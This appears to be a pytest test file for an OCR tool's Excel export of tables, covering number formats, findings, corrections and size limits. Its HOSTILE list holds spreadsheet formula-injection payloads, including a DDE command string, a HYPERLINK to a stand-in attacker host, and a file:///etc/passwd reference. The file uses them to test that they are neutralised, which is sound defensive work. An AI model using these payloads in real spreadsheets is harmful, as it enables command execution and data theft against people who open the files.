"""The tables of a result as an Excel file (issue #253), read back by a reader
that shares no code with the writer."""

from collections.abc import Sequence

import pytest
from xlsxwriter.worksheet import Worksheet

from export_support import BOX, element, failed, html, of_tables, result
from slm_ocr.pipeline.export import (
    Correction,
    ExportError,
    ExportFinding,
    ExtraSheet,
    Kind,
    SheetTable,
    sheet_tables,
)
from slm_ocr.pipeline.export_xlsx import to_xlsx
from slm_ocr.pipeline.table_grid import read_table
from slm_ocr.result import Result, TextFormat
from xlsx_reader import Sheet, external_targets, formulas, read_xlsx

STATEMENT = html(
    ["[2x1]Item", "[1x2]Amount"],
    ["Net", "Tax"],
    ["Pens", "1,000.50", "200.10"],
    ["Paper", "2,000.00", "400.00"],
    ["Total", "3,000.50", "600.10"],
    head=2,
    caption="Invoice lines",
)


def book(source: Result, **given: object) -> dict[str, Sheet]:
    return read_xlsx(to_xlsx(source, **given))  # type: ignore[arg-type]


def one_column(*texts: str) -> dict[str, Sheet]:
    return book(of_tables(html(["Value"], *([text] for text in texts), head=1)))


def listed(sheet: Sheet) -> list[dict[str, object]]:
    """The rows of a list sheet below the row that heads it, by its headings.
    Lines above the heading row are notes."""
    rows = sheet.rows()
    top = next(n for n, row in enumerate(rows) if row and row[0] == "Table")
    headings = [str(heading) for heading in rows[top]]
    return [dict(zip(headings, row, strict=True)) for row in rows[top + 1 :]]


def said(sheet: Sheet) -> str:
    """The text of a list sheet."""
    return "\n".join(
        str(value) for row in sheet.rows() for value in row if value is not None
    )


def test_a_table_keeps_its_rows_columns_merged_cells_and_header_rows() -> None:
    sheets = book(of_tables(STATEMENT))

    table = sheets["Table 1"]
    assert table.rows() == [
        ["Item", "Amount", None],
        [None, "Net", "Tax"],
        ["Pens", 1000.5, 200.1],
        ["Paper", 2000.0, 400.0],
        ["Total", 3000.5, 600.1],
    ]
    assert table.merged == {"A1:A2", "B1:C1"}
    assert [table.cells[ref].bold for ref in ("A1", "B1", "C2", "A3")] == [
        True,
        True,
        True,
        False,
    ]


def test_the_first_sheet_lists_each_table_with_its_place_and_links_to_it() -> None:
    source = result(
        element(STATEMENT, element_id="p1-1", page=1, order=0),
        element(html(["a", "1"]), element_id="p2-1", page=2, order=1),
        pages=2,
    )

    sheets = book(source)

    assert list(sheets) == [
        "Tables",
        "Findings",
        "Left out",
        "As read",
        "Table 1",
        "Table 2",
    ]
    first, second = listed(sheets["Tables"])
    assert first == {
        "Table": "Table 1",
        "Page": 1.0,
        "Element": "p1-1",
        "Box left": BOX[0],
        "Box top": BOX[1],
        "Box right": BOX[2],
        "Box bottom": BOX[3],
        "Rows": 5.0,
        "Columns": 3.0,
        "Status": "read",
        "Findings": "none",
        "Caption": "Invoice lines",
    }
    assert (second["Table"], second["Page"]) == ("Table 2", 2.0)
    assert list(sheets["Tables"].links.values()) == ["'Table 1'!A1", "'Table 2'!A1"]
    notes = said(sheets["Tables"])
    assert "No corrections are in these tables." in notes
    assert "no box for a cell" in notes
    assert "does not mean that a table is right" in notes


def test_a_cell_with_a_finding_is_marked_with_the_reason_in_words() -> None:
    wrong = html(["a", "1.00"], ["b", "2.00"], ["Total", "4.00"])

    sheets = book(of_tables(wrong))

    table = sheets["Table 1"]
    for ref in ("B1", "B2", "B3"):
        assert table.cells[ref].fill
        assert "stated as 4.00" in table.comments[ref]
        assert table.comments[ref].startswith("Does not add up: ")
    assert not table.cells["A1"].fill
    assert set(table.comments) == {"B1", "B2", "B3"}
    [finding] = listed(sheets["Findings"])
    assert finding == {
        "Table": "Table 1",
        "Page": 1.0,
        "Element": "p1-1",
        "Rows": "1, 2, 3",
        "Columns": "2",
        "Kind": "Does not add up",
        "Check": "table",
        "Reason": finding["Reason"],
        "Found": "4.00",
        "Expected": "3.00",
    }
    assert "stated as 4.00" in str(finding["Reason"])
    assert sheets["Findings"].links == {"A2": "'Table 1'!B1"}
    [row] = listed(sheets["Tables"])
    assert row["Findings"] == "1 does not add up"


def test_a_finding_about_a_row_marks_the_whole_row() -> None:
    short = html(["a", "1", "2"], ["b", "3", "4"], ["c", "5", "6"], ["d", "7"])

    table = book(of_tables(short))["Table 1"]

    assert set(table.comments) == {"A4", "B4"}
    assert table.comments["A4"].startswith("Doubtful: ")


def test_a_total_that_could_not_be_judged_is_listed_and_marks_nothing() -> None:
    percentages = html(["a", "1 %"], ["b", "2 %"], ["Total", "4 %"])

    sheets = book(of_tables(percentages))

    [finding] = listed(sheets["Findings"])
    assert finding["Kind"] == "Could not be judged"
    assert "percentages are not added" in str(finding["Reason"])
    assert sheets["Table 1"].comments == {}
    [row] = listed(sheets["Tables"])
    assert row["Findings"] == "1 could not be judged"


def test_failed_and_unread_tables_are_listed_as_such() -> None:
    source = result(
        failed(element_id="p1-1", order=0),
        element("", element_id="p1-2", order=1),
        element(
            "# Page\n\n| a | b |\n|---|---|\n| 1 | 2 |",
            element_id="p1-3",
            order=2,
            kind="other",
            text_format="markdown",
        ),
        element(html(["a"]), element_id="p1-4", order=3),
        failed(element_id="p1-5", order=4, kind="paragraph"),
    )

    sheets = book(source)

    assert list(sheets) == ["Tables", "Findings", "Left out", "As read", "Table 4"]
    rows = listed(sheets["Tables"])
    assert [(row["Table"], row["Status"]) for row in rows] == [
        ("Table 1", "failed: the engine did not answer"),
        (
            "Table 2",
            "not read: it is empty, past the size limits or not a table that can "
            "be read",
        ),
        ("Table 3", "not read: a table inside the text of a whole page"),
        ("Table 4", "read"),
    ]
    assert [row["Rows"] for row in rows] == [None, None, None, 1.0]
    assert "1 other part of the document could not be read" in said(sheets["Tables"])
    failures = listed(sheets["Findings"])
    assert [(f["Element"], f["Kind"]) for f in failures] == [
        ("p1-1", "Failed"),
        ("p1-5", "Failed"),
    ]
    assert "paragraph" in str(failures[1]["Reason"])


def test_a_result_without_tables_says_so() -> None:
    sheets = book(result(element("Words.", kind="paragraph", text_format=None)))

    assert list(sheets) == ["Tables", "Findings", "Left out", "As read"]
    assert "No table was found." in said(sheets["Tables"])


@pytest.mark.parametrize(
    ("text", "value", "number_format"),
    [
        ("7", 7, "0"),
        ("0", 0, "0"),
        ("1265", 1265, "0"),
        ("1,265", "1,265", "General"),
        ("1,234,265", 1234265, "#,##0"),
        ("1,265.30", 1265.3, "#,##0.00"),
        ("1.265,30", 1265.3, "#,##0.00"),
        ("1 265,30", 1265.3, "#,##0.00"),
        ("1'265.30", 1265.3, "#,##0.00"),
        ("1,23,456", 123456, "#,##0"),
        ("0.50", 0.5, "0.00"),
        (".50", 0.5, "0.00"),
        ("-5", -5, "0"),
        ("\u22125.0", -5, "0.0"),
        ("5-", -5, "0;0-"),
        ("+5", 5, "+0;-0;0"),
        ("+1 250,50", 1250.5, "+#,##0.00;-#,##0.00;#,##0.00"),
        ("(120.00)", -120, "0.00;(0.00)"),
        ("($1,200.50)", -1200.5, '"$"#,##0.00;("$"#,##0.00)'),
        ("12 %", 0.12, "0 %"),
        ("12.5%", 0.125, "0.0%"),
        ("(3%)", -0.03, "0%;(0%)"),
        ("\u20ac 0,05", 0.05, '"\u20ac" 0.00'),
        ("$5", 5, '"$"0'),
        ("1.265,00 EUR", 1265, '#,##0.00" EUR"'),
        ("Rs. 500", 500, '"Rs." 0'),
        ("1,200.00*", 1200, "#,##0.00"),
        ("**12.50**", 12.5, "0.00"),
        ("2024", 2024, "0"),
        ("123456789012345", 123456789012345, "0"),
    ],
)
def test_a_certain_number_is_a_number_shown_as_it_was_printed(
    text: str, value: float | str, number_format: str
) -> None:
    sheets = one_column(text)

    cell = sheets["Table 1"].cells["A2"]
    assert (cell.value, cell.number_format) == (value, number_format)
    if not isinstance(value, str):
        [kept] = listed(sheets["As read"])
        assert (kept["Cell"], kept["Text as read"]) == ("A2", text)


@pytest.mark.parametrize(
    "text",
    [
        "000123",
        "007",
        "0 123",
        "1234567890123456",
        "4111 1111 1111 1111",
        "+49 170 123 456",
        "12,345,678,901,234.56",
        "0.000000000000000001",
        "12.03.2024",
        "2024-03-12",
        "12/03/2024",
        "3:45",
        "250.00 CR",
        "250.00 Dr",
        "12k",
        "5 lakh",
        "1.265",
        "12,265",
        "($1,200)",
        "N/A",
        "-",
        "",
        "12 34",
        "1e5",
        "\u2460",
        "\u00bd",
    ],
)
def test_everything_else_is_text_exactly_as_read(text: str) -> None:
    sheets = one_column("x", text)

    assert sheets["Table 1"].value("A3") == (text or None)
    assert listed(sheets["As read"]) == []


def test_a_column_settles_what_an_ambiguous_number_is() -> None:
    sheets = one_column("1,265", "12.50")

    assert sheets["Table 1"].value("A2") == 1265
    assert sheets["Table 1"].cells["A2"].number_format == "#,##0"


@pytest.mark.parametrize(
    "texts",
    [
        ("1.250", "2"),
        ("1.125", "3", "7"),
        ("1,250", "2"),
        ("123456789012345", "1,265"),
    ],
)
def test_a_number_never_changes_beside_whole_numbers(
    texts: tuple[str, ...],
) -> None:
    table = one_column(*texts)["Table 1"]

    for row, text in enumerate(texts, start=2):
        if "," in text or "." in text:
            assert table.value(f"A{row}") == text


def test_heading_rows_stay_text_and_the_scale_is_not_applied() -> None:
    scaled = html(["2024"], ["5"], head=1, caption="in thousands")

    table = book(of_tables(scaled))["Table 1"]

    assert table.rows() == [["2024"], [5.0]]


HOSTILE = [
    "=1+1",
    '=HYPERLINK("http://evil.example/?x","open")',
    "=cmd|' /C calc'!A0",
    "+1+1",
    "-1+1",
    "@SUM(A1)",
    "-",
    "http://evil.example/",
    "mailto:someone@evil.example",
    "file:///etc/passwd",
    "external:other.xlsx",
    "internal:Tables!A1",
    "[1]Sheet1!A1",
    "{=1+1}",
    "a & <b> \"c\" 'd' ]]>",
    "_x0041_ and _x005F_",
]


@pytest.mark.parametrize("text", HOSTILE)
def test_text_from_a_document_is_text_and_never_a_formula_or_a_link(
    text: str,
) -> None:
    source = of_tables(html([text], [text, "1"], head=1, caption=text))

    written = to_xlsx(source)

    sheets = read_xlsx(written)
    table = sheets["Table 1"]
    assert (table.value("A1"), table.value("A2")) == (text, text)
    assert listed(sheets["Tables"])[0]["Caption"] == text
    assert formulas(written) == []
    assert external_targets(written) == []
    assert table.links == {}
    assert set(sheets["Tables"].links.values()) == {"'Table 1'!A1"}
    assert table.cells["A2"].quote_prefix is (text[0] in "=+-@")


@pytest.mark.parametrize(
    ("text", "kept"),
    [
        ("\t=1+1", "\t=1+1"),
        ("\r=1+1", "\r=1+1"),
        ("\n=1+1", "\n=1+1"),
        ("a\x00b\x01c\x0bd\x1fe", "a\x00b\x01c\x0bd\x1fe"),
        ("a\ufffeb\uffffc", "a\ufffeb\uffffc"),
        ("a\ud800b", "a\ufffdb"),
        ("\U0001f600 e\u0301", "\U0001f600 e\u0301"),
    ],
)
def test_characters_that_xml_forbids_are_written_so_that_the_file_is_sound(
    text: str, kept: str
) -> None:
    # A correction can hold what a table's markup cannot.
    fix = Correction(element_id="p1-1", row=1, column=1, read="x", now=text)

    written = to_xlsx(of_tables(html(["x"])), corrections=[fix])

    sheets = read_xlsx(written)
    assert sheets["Table 1"].value("A1") == kept
    assert sheets["Table 1"].cells["A1"].quote_prefix is (text[0] in "\t\r\n")
    assert formulas(written) == []


def test_a_text_too_long_for_a_cell_is_listed_and_the_rest_is_written() -> None:
    long = "secret" * 6000
    source = of_tables(html(["a", long], caption=long), html(["b", "1.5"]))

    sheets = book(source)

    assert sheets["Table 2"].rows() == [["b", 1.5]]
    held = sheets["Table 1"].value("B1")
    assert isinstance(held, str)
    assert held.startswith("Left out: more than 32,767 characters")
    first, second = listed(sheets["Tables"])
    assert first["Status"] == "read; 2 texts are too long for a cell: see Left out"
    assert str(first["Caption"]).startswith("Left out: ")
    assert second["Status"] == "read"
    assert [(row["Table"], row["Why"]) for row in listed(sheets["Left out"])] == [
        ("Table 1", "more than the 32,767 characters of a cell: Table 1, cell B1"),
        ("Table 1", "more than the 32,767 characters of a cell: Tables, cell L6"),
    ]
    assert "2 texts are too long for a cell of Excel" in said(sheets["Tables"])


def test_the_limit_of_a_cell_counts_as_excel_does() -> None:
    faces = "\U0001f600" * 16_384  # Two units each.

    over = book(of_tables(html([faces])))["Table 1"].value("A1")
    under = book(of_tables(html([faces[:-1]])))["Table 1"].value("A1")

    assert str(over).startswith("Left out: ")
    assert under == faces[:-1]


@pytest.mark.parametrize(
    "text",
    [
        "| A |\n|---|\n| 1 |\n\n| B |\n|---|\n| 2 |",
        "| A |\n|---|\n| 1 |\n\n| 2 |\n| 3 |",
        "Amounts in thousands\n| A |\n|---|\n| 1 |\nAll audited.",
    ],
)
def test_everything_of_an_element_is_in_the_file_or_listed_as_left_out(
    text: str,
) -> None:
    source = result(element(text, text_format="markdown"))

    sheets = book(source)

    [row] = listed(sheets["Tables"])
    assert row["Status"] == "read in part: see Left out"
    written = {
        str(value)
        for name in ("Table 1", "Left out")
        for line in sheets[name].rows()
        for value in line
    }
    for line in filter(None, text.split("\n")):
        for part in line.strip("| ").split("|"):
            if not set(part) <= set("-: "):
                assert any(part.strip() in value for value in written), part
    left = listed(sheets["Left out"])
    assert {row["Why"] for row in left} == {
        "outside the cells and the caption of the table that was read"
    }
    assert "not in the tables" in said(sheets["Tables"])


def test_comments_hold_a_few_reasons_and_point_to_the_rest() -> None:
    findings = [
        ExportFinding(
            kind=Kind.DOUBTFUL,
            page=1,
            element_id="p1-1",
            rows=(1,),
            reason=f"reason {number}",
        )
        for number in range(5)
    ]

    sheets = read_xlsx(to_xlsx(of_tables(html(["a"])), findings))

    assert sheets["Table 1"].comments["A1"].splitlines() == [
        "Doubtful: reason 0",
        "Doubtful: reason 1",
        "Doubtful: reason 2",
        "2 more: see the Findings sheet.",
    ]


@pytest.mark.parametrize(
    ("tables", "limit"),
    [
        ([html(["a"])] * 4, "more than 3 tables"),
        ([html(["a", "b", "c"], ["d", "e", "f"])] * 2, "more than 10 cells"),
    ],
)
def test_a_result_too_large_for_one_workbook_is_refused_before_the_checks(
    tables: list[str], limit: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("slm_ocr.pipeline.export_xlsx._MAX_TABLES", 3)
    monkeypatch.setattr("slm_ocr.pipeline.export_xlsx._MAX_AREA", 10)

    def checked(table: object) -> object:
        raise AssertionError("checked")

    monkeypatch.setattr("slm_ocr.pipeline.export.check_table", checked)

    with pytest.raises(ExportError, match=limit) as raised:
        to_xlsx(of_tables(*tables))

    assert "CSV" in str(raised.value)


def test_a_finding_too_long_for_a_comment_is_on_the_findings_sheet_alone() -> None:
    source = of_tables(html(["a"]))
    findings = [
        ExportFinding(
            kind=Kind.DOUBTFUL,
            page=1,
            element_id="p1-1",
            rows=(1,),
            reason=letter * 20_000,
        )
        for letter in "ab"
    ]

    sheets = read_xlsx(to_xlsx(source, findings))

    assert "see the Findings sheet" in sheets["Table 1"].comments["A1"]
    assert [f["Reason"] for f in listed(sheets["Findings"])] == [
        "a" * 20_000,
        "b" * 20_000,
    ]


def test_a_wide_and_a_long_table_are_written_whole() -> None:
    wide = html([str(n) for n in range(200)])
    long = html(*([f"r{n}"] for n in range(2000)))

    sheets = book(of_tables(wide, long))

    assert sheets["Table 1"].value("GR1") == 199
    assert sheets["Table 2"].value("A2000") == "r1999"


def test_past_the_number_formats_excel_takes_cells_stay_text() -> None:
    signs = ["$", "\u20ac", "\u00a3", "\u20b9", "\u00a5", "USD", "EUR", "GBP"]
    rows = [
        [f"{sign}{gap}1.{'5' * places}{'%' * percent}"]
        for sign in signs
        for gap in ("", " ")
        for places in range(1, 9)
        for percent in (0, 1)
    ]

    table = book(of_tables(html(*rows)))["Table 1"]

    formats = {cell.number_format for cell in table.cells.values()}
    assert len(rows) == 256
    assert len(formats - {"General"}) == 190
    kept = [
        cell.value for cell in table.cells.values() if cell.number_format == "General"
    ]
    assert len(kept) == 66
    assert all(isinstance(value, str) for value in kept)


def corrected(*fixes: Correction, source: Result | None = None) -> dict[str, Sheet]:
    wrong = html(["a", "1.00"], ["b", "2.00"], ["Total", "4.00"])
    return book(source or of_tables(wrong), corrections=list(fixes))


def test_corrections_are_in_the_tables_and_the_checks_run_on_them() -> None:
    fix = Correction(
        element_id="p1-1",
        row=3,
        column=2,
        read="4.00",
        now="3.00",
        at="2027-01-05T10:12:00Z",
    )

    sheets = corrected(fix)

    table = sheets["Table 1"]
    assert table.value("B3") == 3
    assert table.cells["B3"].fill
    assert table.comments["B3"] == "Corrected by a person. It was read as: 4.00"
    assert listed(sheets["Findings"]) == []
    assert list(sheets)[:4] == ["Tables", "Findings", "Corrections", "Left out"]
    assert listed(sheets["Corrections"]) == [
        {
            "Table": "Table 1",
            "Page": 1.0,
            "Element": "p1-1",
            "Row": 3.0,
            "Column": 2.0,
            "Read": "4.00",
            "Said to be read": "4.00",
            "Corrected to": "3.00",
            "When": "2027-01-05T10:12:00Z",
            "In the tables": "yes",
        }
    ]
    assert sheets["Corrections"].links == {"A2": "'Table 1'!B3"}
    assert "1 correction is in these tables" in said(sheets["Tables"])
    kept = {row["Cell"]: row for row in listed(sheets["As read"])}
    assert kept["B3"]["Text as read"] == "4.00"
    assert kept["B3"]["Corrected to"] == "3.00"
    assert kept["B1"]["Corrected to"] is None


def test_a_correction_that_cannot_be_put_in_is_listed_as_such() -> None:
    source = result(
        element(html(["a", "1"]), order=0),
        element(
            "Words.",
            element_id="p1-2",
            order=1,
            kind="paragraph",
            text_format=None,
        ),
        failed(element_id="p1-3", order=2),
    )
    fixes = [
        Correction(element_id="p1-1", row=1, column=2, read="7", now="8"),
        Correction(element_id="p1-1", row=9, column=1, read="a", now="b"),
        Correction(element_id="p1-2", read="Words.", now="Word."),
        Correction(element_id="p1-3", row=1, column=1, read="a", now="b"),
        Correction(element_id="nowhere", row=1, column=1, read="a", now="b"),
    ]

    sheets = corrected(*fixes, source=source)

    assert sheets["Table 1"].rows() == [["a", 1.0]]
    assert [row["In the tables"] for row in listed(sheets["Corrections"])] == [
        "no: the cell does not read as the correction says",
        "no: the table has no such cell",
        "no: it is not of a table's cell",
        "no: the table was not read",
        "no: the result has no such element",
    ]
    assert listed(sheets["Corrections"])[2]["Page"] == 1.0
    assert "No corrections are in these tables." in said(sheets["Tables"])
    assert "5 corrections are not in them" in said(sheets["Tables"])


def test_two_corrections_of_a_cell_keep_what_was_first_read() -> None:
    source = result(
        element(html(["a", "1"]), order=0),
        element(
            "Words.",
            element_id="p1-2",
            order=1,
            kind="paragraph",
            text_format=None,
        ),
    )
    fixes = [
        Correction(element_id="p1-1", row=1, column=2, read="1", now="2"),
        Correction(element_id="p1-1", row=1, column=2, read="1", now="3"),
        # This one changes nothing.
        Correction(element_id="p1-1", row=1, column=1, read="a", now="a"),
        Correction(element_id="p1-2", row=1, column=1, read="Words.", now="Word."),
    ]

    sheets = corrected(*fixes, source=source)

    table = sheets["Table 1"]
    assert table.rows() == [["a", 3.0]]
    assert table.comments == {"B1": "Corrected by a person. It was read as: 1"}
    assert [row["In the tables"] for row in listed(sheets["Corrections"])] == [
        "yes",
        "yes",
        "yes",
        "no: it is of no table",
    ]


def test_tables_of_a_callers_own_are_checked_where_no_findings_are_given() -> None:
    rows = (["a", "1.00"], ["b", "2.00"], ["Total", "4.00"])
    table = read_table(html(*rows), TextFormat.HTML)

    sheets = read_xlsx(to_xlsx([SheetTable("p1-1", 1, BOX, table)]))

    assert [f["Kind"] for f in listed(sheets["Findings"])] == ["Does not add up"]


def test_past_the_links_a_sheet_takes_a_table_is_named_without_one(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr("slm_ocr.pipeline.export_xlsx._MAX_LINKS", 1)

    index = book(of_tables(html(["a"]), html(["b"])))["Tables"]

    assert [row["Table"] for row in listed(index)] == ["Table 1", "Table 2"]
    assert list(index.links.values()) == ["'Table 1'!A1"]


@pytest.mark.parametrize("cell", ["100", "200"])
def test_a_correction_that_says_something_else_was_read_is_refused(
    cell: str,
) -> None:
    # A correction of another reading of the document: the cell may even hold
    # what it puts.
    fix = Correction(element_id="p1-1", row=1, column=1, read="999", now="100")

    sheets = book(of_tables(html([cell])), corrections=[fix])

    assert sheets["Table 1"].value("A1") == float(cell)
    assert sheets["Table 1"].comments == {}
    [row] = listed(sheets["Corrections"])
    assert row["In the tables"] == ("no: the cell does not read as the correction says")
    assert (row["Read"], row["Said to be read"]) == (cell, "999")
    [kept] = listed(sheets["As read"])
    assert (kept["Text as read"], kept["Corrected to"]) == (cell, None)


def test_a_correction_of_a_text_that_was_not_read_so_is_refused() -> None:
    source = result(
        element("Words.", kind="paragraph", text_format=None),
    )
    fixes = [
        Correction(element_id="p1-1", read="Words.", now="Word."),
        Correction(element_id="p1-1", read="Sword.", now="Word."),
    ]

    sheets = book(source, corrections=fixes)

    assert [
        (row["Read"], row["In the tables"]) for row in listed(sheets["Corrections"])
    ] == [
        ("Words.", "no: it is not of a table's cell"),
        ("Words.", "no: the element does not read as the correction says"),
    ]


def test_a_correction_where_what_was_read_cannot_be_known_says_no_more() -> None:
    source = result(
        element("Words.", kind="paragraph", text_format=None),
        failed(element_id="p1-2", order=1, kind="paragraph"),
    )
    fixes = [
        Correction(element_id="p1-1", block=1, read="Words.", now="Word."),
        Correction(element_id="p1-2", read="Words.", now="Word."),
    ]

    sheets = book(source, corrections=fixes)

    assert [
        (row["Read"], row["In the tables"]) for row in listed(sheets["Corrections"])
    ] == [(None, "no: it is not of a table's cell")] * 2


def test_a_cell_that_the_library_will_not_write_ends_in_a_message(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def refuses(*arguments: object) -> int:
        return -1

    monkeypatch.setattr(Worksheet, "write_string", refuses)

    with pytest.raises(ExportError, match="past the rows or columns"):
        to_xlsx(of_tables(html(["words"])))


def test_corrections_can_be_listed_without_being_put_in() -> None:
    wrong = html(["a", "1.00"], ["b", "2.00"], ["Total", "4.00"])
    fixes = [
        Correction(element_id="p1-1", row=3, column=2, read="4.00", now="3.00"),
        Correction(element_id="p1-1", row=3, column=2, read="9", now="3.00"),
    ]

    sheets = book(of_tables(wrong), corrections=fixes, apply_corrections=False)

    assert sheets["Table 1"].value("B3") == 4
    assert [f["Kind"] for f in listed(sheets["Findings"])] == ["Does not add up"]
    assert [row["In the tables"] for row in listed(sheets["Corrections"])] == [
        "no: the tables are as read",
        "no: the cell does not read as the correction says",
    ]
    assert "These tables are as read. 2 corrections are listed" in said(
        sheets["Tables"]
    )


def test_tables_of_a_callers_own_are_given_as_read() -> None:
    table = read_table(html(["a", "8"]), TextFormat.HTML)
    given = [SheetTable("p1-1", 1, BOX, table)]
    fix = Correction(element_id="p1-1", row=1, column=2, read="7", now="8")

    sheets = read_xlsx(to_xlsx(given, [], [fix]))

    assert listed(sheets["Corrections"])[0]["In the tables"] == (
        "no: the cell does not read as the correction says"
    )


def test_a_callers_tables_findings_and_sheets_are_written() -> None:
    table = read_table(html(["a", "5"]), TextFormat.HTML)
    given = [
        SheetTable("p2-1", 2, BOX, table, block=0),
        SheetTable("p2-1", 2, BOX, table, block=1),
    ]
    findings = [
        ExportFinding(
            kind=Kind.DOES_NOT_ADD_UP,
            page=2,
            element_id="p2-1",
            block=1,
            rows=(1,),
            columns=(2,),
            check="statement",
            reason="=1+1 is not the closing balance.",
            found="5",
            expected="6",
        ),
        ExportFinding(kind=Kind.COULD_NOT_BE_JUDGED, page=2, reason="No balance."),
    ]
    extra = ExtraSheet("Statement", [["Rule", "Answer"], ["=2+2", "holds"]])

    written = to_xlsx(given, findings, extra_sheets=[extra])

    sheets = read_xlsx(written)
    assert list(sheets) == [
        "Tables",
        "Findings",
        "Left out",
        "Statement",
        "As read",
        "Table 1",
        "Table 2",
    ]
    assert sheets["Table 1"].comments == {}
    assert sheets["Table 2"].comments == {
        "B1": "Does not add up: =1+1 is not the closing balance."
    }
    assert [f["Table"] for f in listed(sheets["Findings"])] == ["Table 2", None]
    assert sheets["Statement"].rows() == [["Rule", "Answer"], ["=2+2", "holds"]]
    assert formulas(written) == []


@pytest.mark.parametrize(
    "names",
    [
        [""],
        ["x" * 32],
        ["a/b"],
        ["a[1]"],
        ["'a'"],
        ["History"],
        ["Tables"],
        ["As read"],
        ["left out"],
        ["Table 1"],
        ["one", "ONE"],
    ],
)
def test_a_name_that_no_sheet_may_have_is_refused(names: Sequence[str]) -> None:
    extra = [ExtraSheet(name, []) for name in names]

    with pytest.raises(ExportError, match="sheet"):
        to_xlsx(of_tables(html(["a"])), extra_sheets=extra)


@pytest.mark.parametrize(
    "rows", [[["a"]] * 1_048_577, [["a"] * 16_385]], ids=["rows", "columns"]
)
def test_more_than_a_sheet_holds_is_refused(rows: list[list[str]]) -> None:
    with pytest.raises(ExportError, match="more than a sheet holds"):
        to_xlsx([], [], extra_sheets=[ExtraSheet("Long", rows)])


def test_the_tables_of_a_result_are_those_the_checks_read() -> None:
    [found] = sheet_tables(of_tables(STATEMENT))

    assert (found.element_id, found.page, found.bounding_box) == ("p1-1", 1, BOX)
    assert found.table is not None
    assert found.table.column_count == 3


def test_a_table_the_checks_fail_on_is_written_and_said_not_checked(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def fails(table: object) -> object:
        raise ValueError("words of the document")

    monkeypatch.setattr("slm_ocr.pipeline.export.check_table", fails)

    sheets = book(of_tables(html(["a"])))

    assert sheets["Table 1"].value("A1") == "a"
    [finding] = listed(sheets["Findings"])
    assert finding["Kind"] == "Could not be judged"
    assert finding["Reason"] == "This table could not be checked."
    assert not any(cell.fill for cell in sheets["Table 1"].cells.values())
